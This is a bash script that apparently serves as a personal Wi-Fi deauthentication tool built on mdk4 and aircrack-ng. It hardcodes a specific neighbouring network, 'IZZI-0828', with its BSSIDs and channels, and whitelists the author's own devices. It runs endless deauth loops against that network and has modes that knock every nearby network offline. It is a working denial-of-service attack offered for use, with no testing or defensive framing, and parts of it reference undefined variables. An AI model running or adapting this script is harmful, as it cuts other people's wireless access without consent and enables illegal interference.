#!/bin/bash

# we target IZZI-0828

TARGET_2_4GHZ_CHANNEL="1"
TARGET_5GHZ_CHANNEL="44"
###################################
# MAC ADDR - TABLE - WHITELSIT (DONT DEAUTH THESE)
BSSID_TARGET_24="8C:61:A3:AA:0C:3A"
BSSID_TARGET_50="8C:61:A3:AA:0C:3B"

WHITELIST_T460S="48:8F:4C:FF:8B:65"
WHITELIST_T470="74:E5:F9:66:0F:C1"
WHITELIST_MOM_SAMSUNG="24:F4:0A:68:C7:C7"
WHITELIST_MY_AP_2GHZ="FC:22:1C:30:1C:24"
WHITELIST_MY_AP_5GHZ="48:A4:72:1B:0E:B5"

#
# 48:8F:4C:FF:8B:65  -  T460s (the usb wifi adapter's MAC address, the one we want to whitelist and not deauth) [connected to 48:BD:CE:33:53:18]
# A6:EA:D0:D1:D5:85 - my samsung on the IZZI-HFGU-2.4 2.4ghz [connected to FC:22:1C:30:1C:24]
# AE:D3:35:D8:0C:53 - mom samsung on the IZZI-HFGU 5ghz [connected to 48:A4:72:1B:0E:B5]
# 74:E5:F9:66:0F:C1 - T470 connected to IZZI-HFGU 5ghz [connected to 48:A4:72:1B:0E:B5]
# 48:A4:72:1B:0E:B5 - my laptop AP IZZI-HFGU 5ghz
# FC:22:1C:30:1C:24 - my laptop AP IZZI-HFGU-2.4 2.4ghz
###################################

clear
echo "DEAUTHER - DYNAMIC INTERFACE SELECTION"

# root permisions check / run as root logic
USER=$(whoami)
if [ "$USER" != "root" ]; then
	echo -e "\e[31m Please run this script as root or use sudo \e[0m"
	echo "Please run this script as root or use sudo"
	echo -e "\e[48;5;9m" "\e[1;38;5;16m" "RUNNING ::: sudo $(realpath "$0")" "\e[0m"

	echo -e "\n"

	sudo "$0"

	exit 1
fi

# Checks for package/dependencies installed status and installs them if not already installed
for PACKAGE in aircrack-ng mdk4; do                                                 # the dependencies needed
	if ! apt list --installed $PACKAGE 2>/dev/null | grep -w $PACKAGE >/dev/null; then # the precursor condition to begin checking and installing dependencies
		echo "dependency $PACKAGE is NOT installed .. installing"
		sudo apt update
		sudo apt install -y $PACKAGE

		if ! apt list --installed $PACKAGE 2>/dev/null | grep -w $PACKAGE >/dev/null; then #exits if package is not installed even after installation code was executed...something went wrong
			echo "Posibly didn't install dependency $PACKAGE .. exiting"
			exit
		fi
	fi
done

# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
# HELPER FUNCTIONS
# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

FUN_START_MONITOR() {
	echo "[*] Enabling monitor mode on $INTERFACE..."

	echo "[*] Enabling monitor mode on $INTERFACE..."
	# Capture the monitor interface name (it often changes to wlan0mon)

	sudo ip link set "$INTERFACE" down

	if ! sudo iw dev "$INTERFACE" set type monitor; then
		echo -e "\e[31m[!] Failed to set $INTERFACE to monitor mode. Exiting.\e[0m"
		exit 1
	fi
	sudo ip link set "$INTERFACE" up

	MON_INTERFACE="$INTERFACE"

	if [ ! -z "$MON_INTERFACE" ]; then
		INTERFACE="$MON_INTERFACE"
		echo "[*] Monitor interface is now: $INTERFACE"
	else
		echo -e "\e[33m[!] Warning: Could not confirm monitor interface name change. Continuing with $INTERFACE.\e[0m"
	fi

}

CLEANUP() {
	echo -e "\n\n[!] ATTACK INTERRUPTED. CLEANING UP..."
	if [ ! -z "$INTERFACE" ]; then
		echo "[*] Stopping monitor mode on $INTERFACE..."
		# We use 'stop' to revert the interface to managed mode
		sudo airmon-ng stop "$INTERFACE" >/dev/null 2>&1
		sleep 1 # allow some time for interface to stabilize
		sudo ip link set "$INTERFACE" down
		sleep 1 # allow some time for interface to stabilize
		sudo iw dev "$INTERFACE" set type managed
		sleep 1 # allow some time for interface to stabilize
		sudo ip link set "$INTERFACE" up

	fi
	if [ -f "$TMP_FILE_WHITELIST" ]; then
		rm "$TMP_FILE_WHITELIST"
	fi

	if [ -f "$TMP_FILE_BLACKLIST" ]; then
		rm "$TMP_FILE_BLACKLIST"
	fi

	echo "[+] Done. System restored."
	echo "▓█▓█▓█▓  Done  ▓█▓█▓█▓"
	exit
}

# Trap SIGINT (Ctrl+C), SIGTERM, and EXIT
trap CLEANUP SIGINT SIGTERM EXIT

SELECT_INTERFACE() {
	echo "Scanning for wireless interfaces..."
	interfaces=($(iw dev | grep Interface | awk '{print $2}'))

	if [ ${#interfaces[@]} -eq 0 ]; then
		echo "No wireless interfaces found. Ensure 'iw' is installed and your card is connected."
		exit 1
	fi

	echo "Available Wireless Interfaces:"
	for i in "${!interfaces[@]}"; do
		echo "[$i] ${interfaces[$i]}"
	done

	read -p "Select interface index (0-$((${#interfaces[@]} - 1))): " idx

	if [[ ! "$idx" =~ ^[0-9]+$ ]] || [ "$idx" -ge "${#interfaces[@]}" ]; then
		echo "Invalid selection. Exiting."
		exit 1
	fi

	INTERFACE="${interfaces[$idx]}"
	echo "Selected Interface: $INTERFACE"
}

# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
# ATTACK FUNCTIONS
# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

FUN_DEAUTH_TARGET() {

	echo "███▓▒░  INITIALIZING DEAUTH TARGET WIFI ░▒▓███"

	echo " ▁ ▂ ▃ ▄ ▅ ▆ ▇ █  WHITELISTING MACs  █ ▇ ▆ ▅ ▄ ▃ ▂ ▁"

	echo WHITELIST_T460S="48:8F:4C:FF:8B:65"
	echo WHITELIST_T470="74:E5:F9:66:0F:C1"
	echo WHITELIST_MOM_SAMSUNG="24:F4:0A:68:C7:C7"
	echo WHITELIST_MY_AP_2GHZ="FC:22:1C:30:1C:24"
	echo WHITELIST_MY_AP_5GHZ="48:A4:72:1B:0E:B5"

	TMP_FILE_WHITELIST=$(mktemp /tmp/whitelist_macs_deauther.XXXXXX.txt)

	cat <<-EOF >"$TMP_FILE_WHITELIST"
		$WHITELIST_T460S
		$WHITELIST_T470
		$WHITELIST_MOM_SAMSUNG
		$WHITELIST_MY_AP_2GHZ
		$WHITELIST_MY_AP_5GHZ
	EOF
	cat $TMP_FILE_WHITELIST

	echo "████████████████████████████████████████████████"

	RUNTIME=25   # How many seconds to run each attack
	SLEEP_TIME=3 # How long to wait between them

	FUN_START_MONITOR

	while true; do

		echo "--- Targeting AP 2 (2.4GHz) on Channel $TARGET_2_4GHZ_CHANNEL ---"
		# Note: Using the whitelist is safer here
		sudo timeout $RUNTIME mdk4 $INTERFACE d -B $BSSID_TARGET_24 -W $TMP_FILE_WHITELIST -c $TARGET_2_4GHZ_CHANNEL -s 10

		echo "sleeping for: $SLEEP_TIME seconds"
		sleep $SLEEP_TIME

		echo "--- Targeting AP 1 (5GHz) on Channel $TARGET_5GHZ_CHANNEL ---"
		sudo timeout $RUNTIME mdk4 $INTERFACE d -B $BSSID_TARGET_50 -W $TMP_FILE_WHITELIST -c $TARGET_5GHZ_CHANNEL -s 20

		echo "sleeping for: $SLEEP_TIME seconds"
		sleep $SLEEP_TIME

	done
}

FUN_DEAUTH_TARGET_CHANNEL_HOPPING() {

	echo "███▓▒░  INITIALIZING DEAUTH TARGET WIFI ░▒▓███"

	echo " ▁ ▂ ▃ ▄ ▅ ▆ ▇ █  WHITELISTING MACs  █ ▇ ▆ ▅ ▄ ▃ ▂ ▁"

	echo WHITELIST_T460S="48:8F:4C:FF:8B:65"
	echo WHITELIST_T470="74:E5:F9:66:0F:C1"
	echo WHITELIST_MOM_SAMSUNG="24:F4:0A:68:C7:C7"
	echo WHITELIST_MY_AP_2GHZ="FC:22:1C:30:1C:24"
	echo WHITELIST_MY_AP_5GHZ="48:A4:72:1B:0E:B5"

	TMP_FILE_WHITELIST=$(mktemp /tmp/whitelist_macs_deauther.XXXXXX.txt)

	cat <<-EOF >"$TMP_FILE_WHITELIST"
		$WHITELIST_T460S
		$WHITELIST_T470
		$WHITELIST_MOM_SAMSUNG
		$WHITELIST_MY_AP_2GHZ
		$WHITELIST_MY_AP_5GHZ
	EOF
	cat "$TMP_FILE_WHITELIST"

	echo "████████████████████████████████████████████████"

	FUN_START_MONITOR

	TMP_FILE_BLACKLIST=$(mktemp /tmp/blacklist_macs_deauther.XXXXXX.txt)

	# write blacklist file with MAC addresses to target
	cat <<-EOF >"$TMP_FILE_BLACKLIST"
		$BLACKLIST_TARGET_24
		$BLACKLIST_TARGET_50
	EOF

	while true; do

		sudo mdk4 $INTERFACE d -b "$TMP_FILE_BLACKLIST" -W "$TMP_FILE_WHITELIST" -c h -s 10

	done
}

FUN_DEAUTH_ALL() {
	echo "███▓▒░  INITIALIZING DEAUTH  ALL WIFI ░▒▓███"

	FUN_START_MONITOR

	TMP_FILE_WHITELIST=$(mktemp /tmp/whitelist_macs_deauther.XXXXXX.txt)

	cat <<-EOF >"$TMP_FILE_WHITELIST"
		$WHITELIST_T460S
		$WHITELIST_T470
		$WHITELIST_MOM_SAMSUNG
	EOF
	echo " ▁ ▂ ▃ ▄ ▅ ▆ ▇ █  WHITELISTING MACs  █ ▇ ▆ ▅ ▄ ▃ ▂ ▁"
	cat "$TMP_FILE_WHITELIST"
	echo "████████████████████████████████████████████████"

	sudo mdk4 $INTERFACE d -w "$TMP_FILE_WHITELIST" -c h -s 10
}

FUN_DEAUTH_ALL_EXCEPT_MY_AP() {

	echo "███▓▒░  INITIALIZING DEAUTH  ALL WIFI EXCEPT MY AP & WHITELISTED  ░▒▓███"

	FUN_START_MONITOR

	TMP_FILE_WHITELIST=$(mktemp /tmp/whitelist_macs_deauther.XXXXXX.txt)

	cat <<-EOF >"$TMP_FILE_WHITELIST"
		48:BD:CE:33:53:18
		$WHITELIST_T460S
		$WHITELIST_T470
		$WHITELIST_MOM_SAMSUNG
	EOF
	echo " ▁ ▂ ▃ ▄ ▅ ▆ ▇ █  WHITELISTING MACs  █ ▇ ▆ ▅ ▄ ▃ ▂ ▁"
	cat "$TMP_FILE_WHITELIST"
	echo "████████████████████████████████████████████████"

	sudo mdk4 $INTERFACE d -w "$TMP_FILE_WHITELIST" -c h -s 10

}

FUN_DEAUTH_TARGET_2.4GHZ_ONLY() {
	echo "███▓▒░  INITIALIZING DEAUTH TARGET WIFI 2.4GHz ONLY ░▒▓███"

	FUN_START_MONITOR

	echo "--- Targeting AP 2 (2.4GHz) on Channel $TARGET_2_4GHZ_CHANNEL ---"
	# Note: Using the whitelist is safer here
	sudo mdk4 $INTERFACE d -B $BSSID_TARGET_24 -W /tmp/whitelist-macs.txt -c $TARGET_2_4GHZ_CHANNEL -s 5

}

FUN_DEAUTH_TARGET_5GHZ_ONLY() {
	echo "███▓▒░  INITIALIZING DEAUTH TARGET WIFI 5GHz ONLY ░▒▓███"

	FUN_START_MONITOR

	echo "--- Targeting AP 1 (5GHz) on Channel $TARGET_5GHZ_CHANNEL ---"
	sudo mdk4 $INTERFACE d -B $BSSID_TARGET_50 -W /tmp/whitelist-macs.txt -c $TARGET_5GHZ_CHANNEL -s 5

}
# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::
# PROGRAM ENTRY POINT
# :::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::::

SELECT_INTERFACE

echo -e ""
echo "▓▓▓▒▒▒░░░  input 1 to deauth only hardcoded target wifi channel hopping  ( except whitelist )  ░░░▒▒▒▓▓▓"
echo "▓▓▓▒▒▒░░░  input 2 to deauth only hardcoded target wifi directed channels on both frequencies using one NIC ( except whitelist )  ░░░▒▒▒▓▓▓"
echo "▓▓▓▒▒▒░░░           input 3 to deauth ALL wifi (except whitelist )         ░░░▒▒▒▓▓▓"
echo "▓▓▓▒▒▒░░░           input 4 to deauth ALL wifi (except MY AP / except whitelist)       ░░░▒▒▒▓▓▓"
echo "▓▓▓▒▒▒░░░           input 5 to deauth only hardcoded target wifi 2.4GHz only ( whitelist )         ░░░▒▒▒▓▓▓"
echo "▓▓▓▒▒▒░░░           input 6 to deauth only hardcoded target wifi 5GHz only ( whitelist )         ░░░▒▒▒▓▓▓"
echo -e ""

read -p "INPUT 1, 2, 3, 4, 5 OR 6: " MASTER_COICE

case "$MASTER_COICE" in
1)
	FUN_DEAUTH_TARGET_CHANNEL_HOPPING
	;;
2)
	FUN_DEAUTH_TARGET
	;;
3)
	FUN_DEAUTH_ALL
	;;
4)
	FUN_DEAUTH_ALL_EXCEPT_MY_AP
	;;
5)
	FUN_DEAUTH_TARGET_2.4GHZ_ONLY
	;;
6)
	FUN_DEAUTH_TARGET_5GHZ_ONLY
	;;
*)
	echo "invalid choice. MUST BE 1, 2, 3, 4, 5 OR 6"
	echo "exiting"
	exit 1
	;;
esac

